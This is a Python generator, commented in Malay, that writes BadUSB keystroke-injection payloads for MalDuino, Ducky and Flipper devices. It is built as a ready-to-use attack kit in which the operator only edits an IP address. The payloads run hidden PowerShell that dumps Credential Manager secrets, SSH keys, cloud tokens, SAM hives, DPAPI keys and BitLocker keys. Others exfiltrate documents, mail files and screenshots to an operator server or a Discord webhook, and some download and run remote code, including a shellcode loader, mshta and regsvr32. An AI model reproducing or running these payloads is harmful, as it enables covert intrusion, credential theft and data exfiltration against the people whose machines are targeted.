#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
BadUSB payload library generator -> .txt (MalDuino W / Ducky / Flipper compatible)

Aturan yang dipegang (dari skill badusb-payload-authoring):
  - STRING line dipecah <=95 char (buffer duckduino ~128B, tail hilang kalau panjang)
  - Tiada REM comment dalam build MalDuino
  - DEFAULTDELAY 20 di atas, DELAY 2500 sebelum 'ALT y' (UAC)
  - CRLF line endings, .txt
  - -w hidden -nop -ep bypass setiap kali
  - Guna binari native Windows (netsh, cmdkey, reg, schtasks, wmic, manage-bde...)
  - Zero-setup: operator cuma edit IP

Satu-satunya yang perlu operator edit: #IP# dan #PORT#  (default 192.168.1.100 / 8080)
"""
import os, io

OUT = os.path.dirname(os.path.abspath(__file__))
MAXLEN = 95
IP = "#IP#"
PORT = "#PORT#"
WH = "#WEBHOOK#"
SINK = "#SINK#"
DLY = "DEFAULTDELAY 20\n"

# pembantu unggah pelbagai-sink: UD <fail>
# SINK=http  -> server sendiri (IP:PORT)
# SINK=discord -> webhook Discord (multipart files[0])
UD = (
    "$sg=@{s='" + SINK + "';w='" + WH + "';u='http://" + IP + ":" + PORT + "/up'};"
    "function UD{if(!(Test-Path $args[0])){return};$f=$args[0];$nm=$args[1];"
    "if($sg.s -eq 'discord'){"
    "$b='----bd'+[guid]::NewGuid().ToString('N');"
    "$e=[Text.Encoding]::GetEncoding('iso-8859-1');"
    "if(!$nm){$nm=Split-Path $f -Leaf};$nm=($nm -replace '\.[a-z0-9]{2,5}$','')+'_'+[guid]::NewGuid().ToString().Substring(0,4)+[IO.Path]::GetExtension($f);$y=[IO.File]::ReadAllBytes($f);"
    "$h=\"--$b`r`nContent-Disposition: form-data; name=`\"files[0]`\"; filename=`\"$nm`\"`r`nContent-Type: application/octet-stream`r`n`r`n\";"
    "$t=\"`r`n--$b--`r`n\";$w=New-Object Net.WebClient;"
    "$w.Headers.Add('Content-Type',\"multipart/form-data; boundary=$b\");"
    "try{$w.UploadData($sg.w,'POST',$e.GetBytes($h)+$y+$e.GetBytes($t))|Out-Null}catch{}}"
    "else{try{(New-Object Net.WebClient).UploadFile($sg.u,'POST',$f)|Out-Null}catch{}}"
    "};"
)

# ---------------------------------------------------------------- inti builder
def ps(cmd, uac=False, delay=1800, extra_tail=None):
    """PowerShell payload: pecah STRING <=95, bungkus, tambah UAC kalau perlu."""
    head = "powershell -w hidden -nop -ep bypass -c \""
    out = _wrap(head + cmd + "\"", MAXLEN)

    body = [DLY, "DELAY %d\n" % delay, "GUI r\n", "DELAY 700\n"]
    for o in out:
        body.append("STRING " + o + "\n")
    body.append("ENTER\n")
    if uac:
        body.append("DELAY 2500\nALT y\n")
    if extra_tail:
        body += extra_tail
    return "".join(body)


def psadmin(cmd, **kw):
    kw.setdefault("uac", True)
    return ps(cmd, **kw)


def cmdp(cmd, admin=False, delay=1800):
    """cmd.exe payload untuk arahan native ringkas."""
    body = [DLY, "DELAY %d\n" % delay, "GUI r\n", "DELAY 700\n"]
    for piece in _wrap("cmd /c " + cmd, MAXLEN):
        body.append("STRING " + piece + "\n")
    body.append("ENTER\n")
    body.append("ALT f4\n" if not admin else "")
    if admin:
        body.append("DELAY 2500\nALT y\n")
    return "".join(body)


def _wrap(text, n):
    out, cur = [], ""
    for w in text.split(" "):
        add = w if not cur else " " + w
        if len(cur) + len(add) > n:
            out.append(cur)
            cur = " " + w          # kekalkan space di awal sambungan
        else:
            cur += add
    if cur:
        out.append(cur)
    # potong keras kalau satu token masih panjang
    hard = []
    for piece in out:
        while len(piece) > n:
            hard.append(piece[:n]); piece = piece[n:]
        if piece:
            hard.append(piece)
    return hard


AJ = "Add-Type -AssemblyName System.Windows.Forms|Out-Null;"

# --------------------------------------------------------------- pengumpul
P = []  # (kategori, nama, deskripsi, isi, catatan)
def add(cat, name, desc, body, note=""):
    P.append((cat, name, desc, body, note))

# =============================================================== 01 RECON
C = "01_Recon"
add(C, "sysinfo", "Profile host (OS, CPU, RAM, disk, user, AV)", ps(
    UD+"$o=$env:TEMP+'\\r.txt';'=== "+IP+" ===';"
    "'USER: '+$env:USERNAME+' | '+$env:COMPUTERNAME;whoami /groups | Select-String 'Admin';"
    "Get-CimInstance Win32_OperatingSystem|%{$_.Caption;$_.Version;$_.InstallDate};"
    "Get-CimInstance Win32_ComputerSystem|%{$_.Manufacturer+' '+$_.Model+' RAM '+[math]::Round($_.TotalPhysicalMemory/1GB,1)+'GB'};"
    "Get-CimInstance Win32_Processor|%{$_.Name};"
    "Get-PSDrive C|%{'DISK FREE '+[math]::Round($_.Free/1GB,1)+'GB'};"
    "Get-CimInstance -Namespace root/SecurityCenter2 -Class AntiVirusProduct|%{$_.displayName};"
    "ipconfig|Select-String 'IPv4'|Out-File $o -Encoding utf8;"
    "UD $o 'sysinfo'"))

add(C, "installed_apps", "Senarai aplikasi terpasang (cari software bernilai)", ps(
    UD+"$o=$env:TEMP+'\\ap.txt';"
    "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall /s /v DisplayName 2>$null|"
    "Select-String 'DisplayName'|%{($_.Line -split 'REG_SZ')[1]}|Out-File $o -Encoding utf8;"
    "UD $o 'installed-apps'"))

add(C, "network_map", "ARP, route, DNS, port listen, share", ps(
    UD+"$o=$env:TEMP+'\\n.txt';arp -a;route print;ipconfig /all;netstat -ano|Select-String LISTENING;"
    "net share|Out-File $o -Encoding utf8;"
    "UD $o 'network-map'"))

add(C, "local_admins", "Senarai admin tempatan + kumpulan RDP",
    cmdp("net localgroup administrators & net localgroup \"Remote Desktop Users\""))

add(C, "domain_trust_recon", "Domain, DC, trust, GPO (admin)", psadmin(
    UD+"$o=$env:TEMP+'\\d.txt';'DOMAIN: '+$env:USERDOMAIN;nltest /dsgetdc:$env:USERDOMAIN;nltest /trusted_domains;"
    "nltest /domain_trusts /all_trusts;gpresult /r /scope:computer 2>$null|Out-File $o -Encoding utf8;"
    "UD $o 'domain-trust-recon'"))

add(C, "usb_history", "Rekod USB dipasang (cari backup & kunci)", ps(
    UD+"$o=$env:TEMP+'\\u.txt';$k='HKLM:\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\*';"
    "Get-ItemProperty $k -EA 0|%{$_.FriendlyName+' | '+$_.Mfg}|Out-File $o -Encoding utf8;"
    "UD $o 'usb-history'"))

add(C, "recent_files", "50 fail terkini dibuka (petunjuk kerja user)", ps(
    UD+"$o=$env:TEMP+'\\r.txt';Get-ChildItem $env:APPDATA\\Microsoft\\Windows\\Recent -EA 0|"
    "Sort LastWriteTime -Desc|Select -First 50 FullName,LastWriteTime|Out-File $o -Encoding utf8;"
    "UD $o 'recent-files'"))

add(C, "processes_services", "Proses berjalan + perkhidmatan auto-start", ps(
    UD+"$o=$env:TEMP+'\\p.txt';Get-Process|Sort CPU -Desc|Select -First 40 "
    "Name,Id,WS,Path|Out-File $o -Encoding utf8;Get-Service|Where StartType -eq 'Automatic'|"
    "Select Name,Status,DisplayName|Out-File $o -Append -Encoding utf8;"
    "UD $o 'processes-services'"))

add(C, "env_dump", "Variable persekitaran penuh (path, token, SDK)", ps(
    UD+"Get-ChildItem Env:|Format-List|Out-File $env:TEMP\\e.txt -Encoding utf8;"
    "UD ($env:TEMP+'\\e.txt') 'env-dump'"))

# =============================================================== 02 CREDENTIAL
# =============================================================== 02 CREDENTIAL
C = "02_Credential"

add(C, "rdp_autologon", "Winlogon AutoLogon + RDP: user/domain/host", ps(
    UD+"$o=$env:TEMP+'\\rd.txt';"
    "$w=Get-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon' -EA 0;"
    "@('DefaultUserName','DefaultDomainName','AutoAdminLogon','DefaultPassword')|"
    "Select-Object @{n='k';e={$_}},@{n='v';e={$w.$_}}|"
    "Format-List|Out-String|Out-File $o -Encoding utf8;"
    "Get-ChildItem 'HKCU:\\Software\\Microsoft\\Terminal Server Client\\Default' -EA 0|"
    "Get-ItemProperty|Format-List PSChildName,UsernameHint|Out-String|Out-File $o -Append -Encoding utf8;"
    "UD $o 'rdp-autologon'"))

add(C, "cmdkey_dump", "Credential Manager: dump nilai plaintext + blob base64", ps(
    UD+"$o=$env:TEMP+'\\c.txt';"
    "$src='using System;using System.Runtime.InteropServices;using System.Text;"
    "[StructLayout(LayoutKind.Sequential,CharSet=CharSet.Unicode)]"
    "public class CRED{"
    "public int Flags;public int Type;public string TargetName;public string Comment;"
    "public System.Runtime.InteropServices.ComTypes.FILETIME LastWritten;"
    "public int CredentialBlobSize;public IntPtr CredentialBlob;"
    "public int Persist;public int AttributeCount;public IntPtr Attributes;"
    "public string TargetAlias;public string UserName;}"
    "public class CR{"
    "[DllImport(\"advapi32\",SetLastError=true,CharSet=CharSet.Unicode)]"
    "public static extern bool CredEnumerate(string f,int g,out int c,out IntPtr p);"
    "[DllImport(\"advapi32\")]public static extern void CredFree(IntPtr p);"
    "public static string Go(){"
    "int c;IntPtr p;"
    "if(!CredEnumerate(null,0,out c,out p)){return \"Tiada kredensial (kod \"+Marshal.GetLastWin32Error()+\")\";}"
    "var b=new StringBuilder();"
    "for(int i=0;i<c;i++){"
    "IntPtr e=Marshal.ReadIntPtr(p,i*IntPtr.Size);"
    "var cr=(CRED)Marshal.PtrToStructure(e,typeof(CRED));"
    "b.AppendLine(\"TARGET: \"+cr.TargetName);"
    "b.AppendLine(\"USER: \"+cr.UserName);"
    "if(cr.CredentialBlobSize>0){"
    "var bl=new byte[cr.CredentialBlobSize];"
    "Marshal.Copy(cr.CredentialBlob,bl,0,cr.CredentialBlobSize);"
    "b.AppendLine(\"BLOB64: \"+Convert.ToBase64String(bl));"
    "b.AppendLine(\"PLAIN: \"+Encoding.Unicode.GetString(bl).TrimEnd((char)0));}"
    "b.AppendLine();}"
    "CredFree(p);return b.ToString();}}';"
    "Add-Type -TypeDefinition $src|Out-Null;"
    "[CR]::Go()|Out-File $o -Encoding utf8;"
    "UD $o 'cmdkey-credentials-plain'"))

add(C, "ssh_gpg_keys", "SSH: config + known_hosts + senarai kunci (teks) dan fail kunci (zip)", ps(
    UD+"$o=$env:TEMP+'\\k.txt';"
    "'=== kunci ditemui ==='|Out-File $o -Encoding utf8;"
    "$ss=$env:USERPROFILE+'\\.ssh';"
    "if(Test-Path $ss){"
    "Get-ChildItem $ss -Force -EA 0|%{"
    "$_.Name+' | '+$_.Length+' bait | '+$_.LastWriteTime|Out-File $o -Append -Encoding utf8};"
    "foreach($f in 'config','known_hosts'){"
    "$p=$ss+'\\'+$f;"
    "if(Test-Path $p){"
    "'--- '+$f+' ---'|Out-File $o -Append -Encoding utf8;"
    "Get-Content $p -EA 0|Out-File $o -Append -Encoding utf8}}}"
    "'=== gitconfig ==='|Out-File $o -Append -Encoding utf8;"
    "if(Test-Path \"$env:USERPROFILE\\.gitconfig\"){"
    "Get-Content \"$env:USERPROFILE\\.gitconfig\"|Out-File $o -Append -Encoding utf8}"
    "UD $o 'ssh-keys-text'"))

add(C, "ssh_key_files", "Salinan fail kunci SSH mentah (id_rsa, id_ed25519, gpg)", ps(
    UD+"$o=$env:TEMP+'\\kf';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
    "foreach($i in @(\"$env:USERPROFILE\\.ssh\",\"$env:APPDATA\\gnupg\")){"
    "if(Test-Path $i){Copy-Item $i ($o+'\\'+(Split-Path $i -Leaf)) -Recurse -Force -EA 0}};"
    "$c=@(Get-ChildItem $o -Recurse -File -EA 0).Count;"
    "if($c -gt 0){Compress-Archive -Path (Get-ChildItem ($o+'\\*')|%{$_.FullName}) "
    "-DestinationPath ($env:TEMP+'\\kf.zip') -Force;UD ($env:TEMP+'\\kf.zip') 'ssh-key-files'}"
    "else{'Tiada kunci SSH'|Out-File ($o+'\\_none.txt');UD ($o+'\\_none.txt') 'ssh-key-files'}"))

add(C, "cloud_cli_tokens", "Token CLI cloud: AWS/gh/docker/gcloud/kube sebagai teks sedia guna", ps(
    UD+"$o=$env:TEMP+'\\cl.txt';"
    "'=== AWS ==='|Out-File $o -Encoding utf8;"
    "if(Test-Path \"$env:USERPROFILE\\.aws\\credentials\"){"
    "Get-Content \"$env:USERPROFILE\\.aws\\credentials\"|Out-File $o -Append}else{'tiada'|Out-File $o -Append}"
    "'=== gh hosts ==='|Out-File $o -Append;"
    "if(Test-Path \"$env:APPDATA\\GitHub CLI\\hosts.yml\"){"
    "Get-Content \"$env:APPDATA\\GitHub CLI\\hosts.yml\"|Out-File $o -Append}else{'tiada'|Out-File $o -Append}"
    "'=== docker auth ==='|Out-File $o -Append;"
    "if(Test-Path \"$env:USERPROFILE\\.docker\\config.json\"){"
    "Get-Content \"$env:USERPROFILE\\.docker\\config.json\"|Out-File $o -Append}else{'tiada'|Out-File $o -Append}"
    "'=== npm token ==='|Out-File $o -Append;"
    "if(Test-Path \"$env:USERPROFILE\\.npmrc\"){"
    "Get-Content \"$env:USERPROFILE\\.npmrc\"|Select-String '_authToken|_auth'|Out-File $o -Append}else{'tiada'|Out-File $o -Append}"
    "'=== netrc ==='|Out-File $o -Append;"
    "if(Test-Path \"$env:USERPROFILE\\.netrc\"){Get-Content \"$env:USERPROFILE\\.netrc\"|Out-File $o -Append}else{'tiada'|Out-File $o -Append}"
    "'=== gcloud ==='|Out-File $o -Append;"
    "if(Test-Path \"$env:APPDATA\\gcloud\\credentials.db\"){'ada credentials.db (SQLite)'|Out-File $o -Append}"
    "if(Test-Path \"$env:APPDATA\\gcloud\\application_default_credentials.json\"){"
    "Get-Content \"$env:APPDATA\\gcloud\\application_default_credentials.json\"|Out-File $o -Append}"
    "'=== kube config ==='|Out-File $o -Append;"
    "if(Test-Path \"$env:USERPROFILE\\.kube\\config\"){"
    "Get-Content \"$env:USERPROFILE\\.kube\\config\"|Select-String 'token:|server:'|Out-File $o -Append}else{'tiada'|Out-File $o -Append}"
    "UD $o 'cloud-tokens-plain'"))

add(C, "vault_credentials", "Isi plaintext .git-credentials/.npmrc/.netrc/.pgpass + git remote", ps(
    UD+"$o=$env:TEMP+'\\cr.txt';"
    "foreach($f in '.git-credentials','.npmrc','.netrc','.pgpass'){"
    "$p=Join-Path $env:USERPROFILE $f;"
    "if(Test-Path $p){"
    "('--- '+$f+' ---')|Out-File $o -Append -Encoding utf8;"
    "Get-Content $p -EA 0|Out-File $o -Append -Encoding utf8}}"
    "('=== git remote ===')|Out-File $o -Append -Encoding utf8;"
    "$rd=@('Desktop','Documents','Projects','dev','src','Downloads');"
    "foreach($d in $rd){"
    "$b=Join-Path $env:USERPROFILE $d;if(!(Test-Path $b)){continue};"
    "Get-ChildItem $b -Depth 3 -Directory -Filter .git -EA 0|"
    "Select-Object -First 8|ForEach-Object{"
    "git -C (Split-Path $_.FullName -Parent) remote -v 2>$null|Out-File $o -Append -Encoding utf8}};"
    "UD $o 'credentials-plaintext'"))

add(C, "vault_files", "Fail kredensial mentah: id_rsa/.kdbx/.ppk", ps(
    UD+"$o=$env:TEMP+'\\vf';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
    "$ss=$env:USERPROFILE+'\\.ssh';"
    "if(Test-Path $ss){Copy-Item ($ss+'\\id_*') $o -Force -EA 0}"
    "foreach($d in 'Desktop','Documents'){"
    "$b=Join-Path $env:USERPROFILE $d;if(!(Test-Path $b)){continue};"
    "Get-ChildItem $b -File -Filter *.kdbx -EA 0|Select-Object -First 5|Copy-Item -Destination $o -Force -EA 0;"
    "Get-ChildItem $b -File -Filter *.ppk -EA 0|Select-Object -First 5|Copy-Item -Destination $o -Force -EA 0}"
    "$c=@(Get-ChildItem $o -File -EA 0).Count;"
    "if($c -gt 0){Compress-Archive -Path ($o+'\\*') -DestinationPath ($env:TEMP+'\\vf.zip') -Force;"
    "UD ($env:TEMP+'\\vf.zip') 'credential-files'}"
    "else{'Tiada fail kredensial'|Out-File ($o+'\\_none.txt');UD ($o+'\\_none.txt') 'credential-files'}"))

add(C, "vpn_phonebook", "Profil VPN: nama + host (teks) dan fail .pbk mentah", ps(
    UD+"$o=$env:TEMP+'\\vpn.txt';"
    "'=== profil VPN ==='|Out-File $o -Encoding utf8;"
    "$d=\"$env:APPDATA\\Microsoft\\Network\\Connections\\Pbk\";"
    "if(Test-Path $d){"
    "Get-ChildItem $d -Force -EA 0|%{"
    "$_.FullName|Out-File $o -Append -Encoding utf8;"
    "Get-Content $_.FullName -EA 0|Select-String 'EntryName|VPNStrategy|PhoneNumber|Destination'|"
    "%{$_.Line.Trim()}|Out-File $o -Append -Encoding utf8}}"
    "'=== profil sistem ==='|Out-File $o -Append -Encoding utf8;"
    "$p=\"$env:PROGRAMDATA\\Microsoft\\Network\\Connections\\Pbk\";"
    "if(Test-Path $p){Get-ChildItem $p -EA 0|%{$_.Name|Out-File $o -Append -Encoding utf8}}"
    "UD $o 'vpn-profiles'"))

add(C, "bitlocker_keys", "Kunci pemulihan BitLocker + status (admin)", psadmin(
    UD+"$o=$env:TEMP+'\\bl.txt';"
    # paksa teks, bukan objek
    "manage-bde -status 2>&1|Out-String|Out-File $o -Encoding utf8;"
    "foreach($d in 'C:'){"
    "'=== protector '+$d+' ==='|Out-File $o -Append -Encoding utf8;"
    "manage-bde -protectors -get $d 2>&1|Out-String|Out-File $o -Append -Encoding utf8}"
    "UD $o 'bitlocker-keys'"))

add(C, "ntlm_hash_dump", "Dump hive SAM/SYSTEM/SECURITY mentah (perlu admin, buka guna secretsdump)", psadmin(
    UD+"$o=$env:TEMP+'\\h';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
    "reg save HKLM\\SAM ($o+'\\SAM') /y|Out-Null;reg save HKLM\\SYSTEM ($o+'\\SYSTEM') /y|Out-Null;"
    "reg save HKLM\\SECURITY ($o+'\\SECURITY') /y|Out-Null;"
    "Compress-Archive -Path (Get-ChildItem ($o+'\\*')|%{$_.FullName}) -DestinationPath ($env:TEMP+'\\h.zip') -Force;"
    "UD ($env:TEMP+'\\h.zip') 'ntlm-hives'"))
add(C, "dpapi_masterkeys", "Master key DPAPI user (nyahsulit fail .pfx/.rdp)", ps(
    UD+"$o=$env:TEMP+'\\d';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
    "$s=$env:APPDATA+'\\Microsoft\\Protect';"
    "Get-ChildItem $s -Recurse -File -EA 0|Copy-Item -Destination $o -Force -EA 0;"
    "Get-ChildItem $s -Recurse -Directory -EA 0|%{"
    "Get-ChildItem $_.FullName -File -EA 0|Copy-Item -Destination $o -Force -EA 0};"
    "$z=$env:TEMP+'\\d.zip';"
    "if(@(Get-ChildItem $o -File -EA 0).Count -gt 0){"
    "Compress-Archive -Path ($o+'\\*') -DestinationPath $z -Force}else{"
    "Get-ChildItem $s -Recurse -EA 0|%{$_.FullName}|Out-File ($z+'.txt')};"
    "if(Test-Path $z){UD $z 'dpapi-masterkeys'}else{UD ($z+'.txt') 'dpapi-masterkeys'}"))

add(C, "ntlm_hash_text", "Hash NTLM sebagai teks sedia crack (format secretsdump, perlu admin)", psadmin(
    UD+"$o=$env:TEMP+'\\hn';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
    "reg save HKLM\\SAM ($o+'\\SAM') /y|Out-Null;reg save HKLM\\SYSTEM ($o+'\\SYSTEM') /y|Out-Null;"
    "$t=$o+'\\hash.txt';@('=== hive ===')|Out-File $t -Encoding utf8;"
    "reg query HKLM\\SAM\\SAM\\Domains\\Account\\Users /s 2>$null|"
    "Select-String 'Users\\'|%{"
    "$rid=($_.Line.Trim() -split '\\')[-1];"
    "reg query \"HKLM\\SAM\\SAM\\Domains\\Account\\Users\\$rid\" /v V 2>$null|"
    "Select-String 'REG_BINARY'|%{"
    "$h=(($_.Line -split 'REG_BINARY')[1].Trim() -replace '\\s','');"
    "if($h.Length -ge 100){"
    "('{0}:{1}:{2}:{3}:::' -f 'RID'+$rid,[int]$rid,$h.Substring(0,32).ToUpper(),$h.Substring(32,32).ToUpper())|"
    "Out-File $t -Append -Encoding utf8}}}"
    "'=== hive untuk secretsdump ==='|Out-File $t -Append;"
    "Compress-Archive -Path (Get-ChildItem ($o+'\\*')|%{$_.FullName}) -DestinationPath ($o+'\\hives.zip') -Force;"
    "UD $t 'ntlm-hashes-text'"))

# =============================================================== 03 EXFIL
C = "03_Exfil"
add(C, "documents", "Dokumen dalam Desktop/Documents/Downloads (<20MB)", ps(
    "$z=$env:TEMP+'\\doc.zip';"
    "$src=@(\"$env:USERPROFILE\\Desktop\",\"$env:USERPROFILE\\Documents\",\"$env:USERPROFILE\\Downloads\")|Where {Test-Path $_};"
    "Get-ChildItem $src -Recurse -Depth 2 -Force -EA 0|"
    "Where {$_.Length -lt 20MB -and $_.Name -notlike '~*' -and $_.Extension -match '^\\.(docx?|xlsx?|pptx?|pdf|csv|rtf|txt)$'}|"
    "Select -First 150|ForEach-Object{$_.FullName}|"
    "ForEach-Object -Begin {$a=@()} -Process {$a+=$_};"
    "Compress-Archive -Path $a -Dest $z -Force;"
    "if(Test-Path $z){$w=New-Object Net.WebClient;"
    "$w.UploadFile('http://"+IP+":"+PORT+"/up','POST',$z)|Out-Null}"))


add(C, "desktop_snapshot", "Desktop + Documents + Downloads (recursive, cap 20MB/fail)", ps(
    UD+"$z=$env:TEMP+'\\dd.zip';$a=@();"
    "foreach($d in 'Desktop','Documents','Downloads'){"
    "$b=Join-Path $env:USERPROFILE $d;if(!(Test-Path $b)){continue};"
    "Get-ChildItem -LiteralPath $b -Force -File -EA 0|Where {$_.Length -lt 20MB -and $_.Name -notlike '~*'}|"
    "Select-Object -First 120|ForEach-Object{$a+=$_.FullName}};"
    "if($a.Count -gt 0){Compress-Archive -LiteralPath $a -Dest $z -Force;UD $z 'desktop-snapshot'}"
    "else{'Tiada fail'|Out-File ($env:TEMP+'\\_none.txt');UD ($env:TEMP+'\\_none.txt') 'desktop-snapshot-none'}"))

add(C, "screenshot", "Screenshot skrin penuh sekarang", ps(
    AJ+UD+";$b=[Windows.Forms.Screen]::PrimaryScreen.Bounds;$bmp=New-Object Drawing.Bitmap $b.Width,$b.Height;"
    "$g=[Drawing.Graphics]::FromImage($bmp);$g.CopyFromScreen($b.Location,[Drawing.Point]::Empty,$b.Size);"
    "$f=$env:TEMP+'\\sc.png';$bmp.Save($f);"
    "UD $f 'screenshot'"))

add(C, "screenshot_loop", "10 screenshot setiap 5 saat", ps(
    AJ+UD+";for($i=1;$i -le 10;$i++){$b=[Windows.Forms.Screen]::PrimaryScreen.Bounds;"
    "$bmp=New-Object Drawing.Bitmap $b.Width,$b.Height;"
    "$g=[Drawing.Graphics]::FromImage($bmp);$g.CopyFromScreen($b.Location,[Drawing.Point]::Empty,$b.Size);"
    "$f=$env:TEMP+'\\s'+$i+'.png';$bmp.Save($f);"
    "UD $f 'screenshot-loop';"
    "$bmp.Dispose();$g.Dispose();Start-Sleep 5}"))

add(C, "code_repos", "Fail konfig projek (.env/package.json) + manifest senarai", ps(
    UD+"$o=$env:TEMP+'\\cd';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
    "$m=@();"
    "Get-ChildItem $env:USERPROFILE -Recurse -Depth 2 -Force -File -EA 0|"
    "Where {$_.Name -in @('.env','package.json','docker-compose.yml') -and $_.Length -lt 1MB}|"
    "Select-Object -First 120|ForEach-Object{"
    "$m+=$_.FullName;Copy-Item $_.FullName ($o+'\\'+$_.Name+'_'+[guid]::NewGuid().ToString().Substring(0,4)) -Force -EA 0};"
    "if($m.Count -gt 0){"
    "$m|Out-File ($o+'\\manifest.txt') -Encoding utf8;"
    "Compress-Archive -Path ($o+'\\*') -DestinationPath ($env:TEMP+'\\cd.zip') -Force;"
    "UD ($env:TEMP+'\\cd.zip') 'code-repos'}"
    "else{'Tiada fail konfig'|Out-File ($o+'\\_none.txt');UD ($o+'\\_none.txt') 'code-repos-none'}"))

add(C, "minus_desktop_mirror", "Salinan penuh Desktop (semua fail, tanpa tapisan)", ps(
    UD+"$z=$env:TEMP+'\\dsk.zip';$a=@();"
    "Get-ChildItem -LiteralPath ($env:USERPROFILE+'\\Desktop') -Force -File -EA 0|"
    "Where {$_.Length -lt 30MB -and $_.Name -notlike '~*'}|Select-Object -First 150|"
    "ForEach-Object{$a+=$_.FullName};"
    "if($a.Count -gt 0){Compress-Archive -LiteralPath $a -Dest $z -Force;UD $z 'desktop-mirror'}"
    "else{'Tiada fail'|Out-File ($env:TEMP+'\\_n.txt');UD ($env:TEMP+'\\_n.txt') 'desktop-mirror-none'}"))

add(C, "excel_financial", "Spreadsheet/CSV + manifest senarai fail", ps(
    UD+"$o=$env:TEMP+'\\xf';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
    "$m=@();"
    "foreach($d in 'Desktop','Documents','Downloads'){"
    "$b=Join-Path $env:USERPROFILE $d;if(!(Test-Path $b)){continue};"
    "Get-ChildItem $b -Force -File -EA 0|Where Name -match '\\.(xlsx|xls|csv)$'|"
    "Where {$_.Length -lt 10MB -and $_.Name -notlike '~$*'}|"
    "Select-Object -First 60|ForEach-Object{"
    "$m+=$_.FullName;Copy-Item $_.FullName ($o+'\\'+$_.Name+'_'+[guid]::NewGuid().ToString().Substring(0,4)) -Force -EA 0}};"
    "if($m.Count -gt 0){"
    "$m|Out-File ($o+'\\manifest.txt') -Encoding utf8;"
    "Compress-Archive -Path ($o+'\\*') -DestinationPath ($env:TEMP+'\\xf.zip') -Force;"
    "UD ($env:TEMP+'\\xf.zip') 'excel-financial'}"
    "else{'Tiada spreadsheet'|Out-File ($o+'\\_none.txt');UD ($o+'\\_none.txt') 'excel-financial-none'}"))

add(C, "email_export", "Dump profil Outlook + OST/PST path (admin)", ps(
    UD+"$o=$env:TEMP+'\\em.txt';Get-ChildItem \"$env:LOCALAPPDATA\\Microsoft\\Outlook\" -EA 0|"
    "Select Name,Length,LastWriteTime|Out-File $o -Encoding utf8;"
    "Get-ItemProperty 'HKCU:\\Software\\Microsoft\\Office\\*\\Outlook\\Profiles\\*' -EA 0|"
    "Select PSChildName,EMail,DisplayName,HomeServer|"
    "Format-List|Out-String|Out-File $o -Append -Encoding utf8;"
    "UD $o 'outlook-export'"))

add(C, "outlook_pst_copy", "Salin fail .ost/.pst (mail penuh)", ps(
    UD+"Get-ChildItem \"$env:LOCALAPPDATA\\Microsoft\\Outlook\" -Filter *.ost -EA 0|"
    "Where Length -lt 300MB|Select -First 1|ForEach{"
    "UD ($_.FullName) 'outlook-pst'}"))

add(C, "onedrive_datamirror", "Manifest OneDrive + senarai semua fail awan", ps(
    UD+"Get-ChildItem $env:USERPROFILE -Directory -Force|Where Name -match 'OneDrive|Dropbox|Google Drive'|"
    "Get-ChildItem -Recurse -Depth 3 -EA 0|Select FullName,Length,LastWriteTime|"
    "Out-File $env:TEMP\\od.txt -Encoding utf8;"
    "UD ($env:TEMP+'\\od.txt') 'onedrive-mirror'"))

add(C, "discord_webhook_exfil", "Dokumen -> webhook Discord (sifar server)", ps(
    UD+"$z=$env:TEMP+'\\dc.zip';"
    "Get-ChildItem $env:USERPROFILE+'\\Documents' -Recurse -Depth 2 -EA 0|"
    "Where {$_.Length -lt 5MB -and $_.Name -notlike '~$*'}|Select -First 40|"
    "Compress-Archive -DestinationPath $z -Force;"
    "UD $z 'documents-discord'"))

add(C, "single_file", "Exfil satu fail tertentu (tukar path)", ps(
    UD+"$f=$env:USERPROFILE+'\\Desktop\\_payload_target.docx';"
    "UD $f 'target-file'"))

# =============================================================== 04 EXEC
C = "04_Execution"
add(C, "iex_remote", "Cradle IEX — SEMUA logik server-side (s.ps1)",
    ps("IEX (New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1')"))

add(C, "download_run_exe", "Muat turun & jalankan EXE senyap",
    ps("$f=$env:TEMP+'\\a.exe';(New-Object Net.WebClient).DownloadFile('http://"+IP+":"+PORT+"/a.exe',$f);"
       "Start-Process $f -WindowStyle Hidden"))

add(C, "download_run_msi", "Muat turun & pasang MSI senyap",
    ps("$f=$env:TEMP+'\\a.msi';(New-Object Net.WebClient).DownloadFile('http://"+IP+":"+PORT+"/a.msi',$f);"
       "Start-Process msiexec -ArgumentList '/i',$f,'/qn','/norestart' -Wait"))

add(C, "run_buffer_shellcode", "Shellcode base64 -> VirtualAlloc -> CreateThread",
    ps("$sc=[Convert]::FromBase64String('BASE64_SHELLCODE_DI_SINI');"
       "$k=Add-Type -MemberDefinition '[DllImport(\"kernel32\")]public static extern IntPtr VirtualAlloc(IntPtr a,uint b,uint c,uint d);"
       "[DllImport(\"kernel32\")]public static extern IntPtr CreateThread(IntPtr a,uint b,IntPtr c,IntPtr d,uint e,IntPtr f);"
       "[DllImport(\"kernel32\")]public static extern uint WaitForSingleObject(IntPtr a,uint b);' "
       "-Name K -Namespace W -PassThru;$p=[W.K]::VirtualAlloc(0,$sc.Length,0x3000,0x40);"
       "[Runtime.InteropServices.Marshal]::Copy($sc,0,$p,$sc.Length);"
       "$t=[W.K]::CreateThread(0,0,$p,0,0,0);[W.K]::WaitForSingleObject($t,0xFFFFFFFF)"))

add(C, "mshta_hta", "Jalankan HTA remote (bypass AMSI kerap)",
    cmdp("mshta http://"+IP+":"+PORT+"/a.hta"))

add(C, "rundll32_shellcode", "Rundll32 + DLL remote", ps(
    "(New-Object Net.WebClient).DownloadFile('http://"+IP+":"+PORT+"/a.dll',$env:TEMP+'\\a.dll');"
    "Start-Process rundll32 -ArgumentList ($env:TEMP+'\\a.dll,Start')"))

add(C, "regsvr32_scrobj", "Regsvr32 /i:http (Squiblydoo)", cmdp(
    "regsvr32 /s /n /u /i:http://"+IP+":"+PORT+"/a.sct scrobj.dll"))

